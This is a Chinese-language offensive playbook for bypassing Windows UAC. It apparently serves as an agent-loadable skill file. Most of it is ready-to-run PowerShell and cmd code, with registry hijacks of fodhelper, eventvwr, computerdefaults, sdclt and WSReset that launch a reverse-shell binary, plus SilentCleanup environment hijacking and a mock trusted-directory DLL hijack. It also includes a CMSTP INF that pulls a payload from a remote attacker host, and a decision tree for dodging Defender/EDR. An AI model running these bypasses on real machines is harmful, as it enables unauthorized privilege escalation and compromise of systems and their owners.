# UAC 绕过技术矩阵

> **加载判据**：当需要选择 UAC 绕过技术、滥用自动提权二进制、或使用伪造受信任目录技巧时加载本文档。
## 1. UAC 基础

### 完整性级别

| 级别 | 令牌 | 访问权限 |
|---|---|---|
| **低** | 受限令牌 | 沙箱化（浏览器等） |
| **中** | 标准用户令牌 | 启用 UAC 的管理员用户的默认状态 |
| **高** | 提权管理员令牌 | 完整本地管理员权限（UAC 同意后） |
| **System** | NT AUTHORITY\SYSTEM | 最高的操作系统级访问权限 |

### UAC 设置（ConsentPromptBehaviorAdmin）

```cmd
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
```

| 取值 | 含义 | 是否可绕过？ |
|---|---|---|
| 0 | 直接提权，不提示 | 无需绕过 |
| 1 | 在安全桌面上要求输入凭据 | 困难 |
| 2 | 在安全桌面上要求同意 | 困难 |
| 3 | 要求输入凭据 | 可能 |
| 4 | 要求同意 | 可能 |
| **5** | **对非 Windows 二进制要求同意（默认）** | **可以 —— 滥用自动提权** |

**关键点**：在默认设置（5）下，清单中声明 `autoElevate=true` 的微软签名二进制会直接以提权方式运行，不弹提示。
## 2. UAC 绕过技术矩阵

| # | 技术 | 被滥用的二进制 | 方法 | Win10 | Win11 | 检测风险 |
|---|---|---|---|---|---|---|
| 1 | **fodhelper** | `fodhelper.exe` | 注册表键劫持 | 是 | 已修补（较新版本） | 中 |
| 2 | **eventvwr** | `eventvwr.exe` | 注册表 `mscfile` 的 shell\open | 是 | 部分可用 | 中 |
| 3 | **computerdefaults** | `computerdefaults.exe` | 注册表 `ms-settings` 委派 | 是 | 部分可用 | 中 |
| 4 | **sdclt** | `sdclt.exe` | App Paths + isolation aware | 是 | 部分可用 | 低 |
| 5 | **DiskCleanup** | `cleanmgr.exe` / schtask | 环境变量（TEMP 路径） | 是 | 是 | 低 |
| 6 | **伪造受信任目录** | 各类自动提权 EXE | 伪造 `C:\Windows \System32\` 路径 | 是 | 是 | 低 |
| 7 | **CMSTP** | `cmstp.exe` | 含命令执行的 INF 文件 | 是 | 是 | 中 |
| 8 | **WSReset** | `wsreset.exe` | 注册表 `ms-settings` 委派 | 是 | 是 | 低 |
| 9 | **SilentCleanup** | 计划任务 | 环境变量 DLL 劫持 | 是 | 部分可用 | 低 |
## 3. 各绕过技术详解

### 3.1 fodhelper.exe 绕过

`fodhelper.exe` 会自动提权，并在启动前检查 `HKCU:\Software\Classes\ms-settings\Shell\Open\command`。

```powershell
# 设置注册表键以劫持执行
New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "cmd.exe /c start C:\temp\rev.exe" -Force
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force

# 触发
Start-Process "C:\Windows\System32\fodhelper.exe" -WindowStyle Hidden

# 清理
Remove-Item -Path "HKCU:\Software\Classes\ms-settings" -Recurse -Force
```

### 3.2 eventvwr.exe 绕过

`eventvwr.exe` 会优先查询 `HKCU:\Software\Classes\mscfile\shell\open\command`。

```powershell
New-Item -Path "HKCU:\Software\Classes\mscfile\shell\open\command" -Force
Set-ItemProperty -Path "HKCU:\Software\Classes\mscfile\shell\open\command" -Name "(default)" -Value "cmd.exe /c C:\temp\rev.exe"

Start-Process "C:\Windows\System32\eventvwr.exe"

Remove-Item -Path "HKCU:\Software\Classes\mscfile" -Recurse -Force
```

### 3.3 computerdefaults.exe 绕过

```powershell
New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "cmd.exe /c C:\temp\rev.exe"
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force

Start-Process "C:\Windows\System32\computerdefaults.exe"

Remove-Item -Path "HKCU:\Software\Classes\ms-settings" -Recurse -Force
```

### 3.4 sdclt.exe 绕过

```powershell
# sdclt.exe 会检查 HKCU 下的 App Paths
New-Item -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\App Paths\control.exe" -Force
Set-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\App Paths\control.exe" -Name "(default)" -Value "cmd.exe"
Set-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\App Paths\control.exe" -Name "Path" -Value "/c C:\temp\rev.exe"

Start-Process "C:\Windows\System32\sdclt.exe"

Remove-Item -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\App Paths\control.exe" -Recurse -Force
```

### 3.5 DiskCleanup / SilentCleanup 绕过

SilentCleanup 计划任务以最高权限运行 `cleanmgr.exe`，并继承用户的环境变量。

```cmd
# 将 %TEMP% 或 %WINDIR% 指向受控路径
set __COMPAT_LAYER=RunAsInvoker
reg add "HKCU\Environment" /v "windir" /d "cmd.exe /c C:\temp\rev.exe &" /f

# 触发该计划任务
schtasks /run /tn \Microsoft\Windows\DiskCleanup\SilentCleanup /I

# 清理
reg delete "HKCU\Environment" /v "windir" /f
```

### 3.6 伪造受信任目录绕过

Windows 基于路径的信任检查存在缺陷：目录名末尾的空格。

```cmd
# 创建伪造目录（注意 "Windows " 结尾的空格）
mkdir "C:\Windows \System32"

# 把自动提权二进制复制到伪造路径
copy C:\Windows\System32\fodhelper.exe "C:\Windows \System32\fodhelper.exe"

# 在伪造目录中放置恶意 DLL（自动提权过程中的 DLL 劫持）
# 该二进制会优先从自己所在目录加载，从而绕过真正的 System32
copy C:\temp\propsys.dll "C:\Windows \System32\propsys.dll"

# 执行 —— 自动提权（路径通过了信任检查）并加载我们的 DLL
"C:\Windows \System32\fodhelper.exe"
```

### 3.7 CMSTP.exe 绕过

```ini
; 保存为 evil.inf
[version]
Signature=$chicago$
AdvancedINF=2.5

[DefaultInstall_SingleUser]
UnRegisterOCXs=UnRegisterOCXSection

[UnRegisterOCXSection]
%11%\scrobj.dll,NI,http://ATTACKER/sct_payload.sct

[Strings]
AppAct = "SOFTWARE\Microsoft\Connection Manager"
ServiceName="Updater"
ShortSvcName="Updater"
```

```cmd
# 执行（通过 COM 接口自动提权）
cmstp.exe /s /ns C:\temp\evil.inf
```

### 3.8 WSReset.exe 绕过

```powershell
New-Item -Path "HKCU:\Software\Classes\AppX82a6gwre4fdg3bt635ber5p5gdqk2gm93\Shell\open\command" -Force
Set-ItemProperty -Path "HKCU:\Software\Classes\AppX82a6gwre4fdg3bt635ber5p5gdqk2gm93\Shell\open\command" -Name "(default)" -Value "cmd.exe /c C:\temp\rev.exe"
New-ItemProperty -Path "HKCU:\Software\Classes\AppX82a6gwre4fdg3bt635ber5p5gdqk2gm93\Shell\open\command" -Name "DelegateExecute" -Value "" -Force

Start-Process "C:\Windows\System32\wsreset.exe"
```## 4. UACME 工具参考

[UACME](https://github.com/hfiref0x/UACME) 实现了 70 多种绕过方法。

```cmd
# Akagi64.exe <方法编号> <命令>
Akagi64.exe 23 cmd.exe        & REM 方法 23：sdclt 绕过
Akagi64.exe 33 cmd.exe        & REM 方法 33：fodhelper 绕过
Akagi64.exe 34 cmd.exe        & REM 方法 34：computerdefaults
Akagi64.exe 61 cmd.exe        & REM 方法 61：wsreset 绕过
```## 5. UAC 绕过决策树

```
需要从中完整性级别提升到高完整性级别？
│
├── 检查 UAC 级别
│   ├── ConsentPromptBehaviorAdmin = 0 → 无需绕过
│   └── 默认（5）→ 可滥用自动提权
│
├── Windows 10（任意版本）？
│   ├── 尝试 fodhelper（最简单、最可靠）
│   ├── 若已修补 → wsreset 或 computerdefaults
│   ├── 若都失败 → 伪造受信任目录 + DLL 劫持
│   └── DiskCleanup / SilentCleanup（环境变量）
│
├── Windows 11？
│   ├── wsreset（在许多版本上仍可用）
│   ├── 伪造受信任目录（可靠）
│   ├── CMSTP（若允许执行 .inf）
│   └── DiskCleanup / SilentCleanup
│
├── Defender/EDR 是否拦截注册表写入？
│   ├── 伪造受信任目录（无需注册表）
│   └── 使用远程 .sct 载荷的 CMSTP
│
└── 所有自动提权绕过都失败？
    ├── 查找存在漏洞的第三方服务（以提权身份运行）
    ├── 若具备 SeImpersonate 则利用（完全跳过 UAC）
    └── 查找以管理员身份运行的计划任务
```
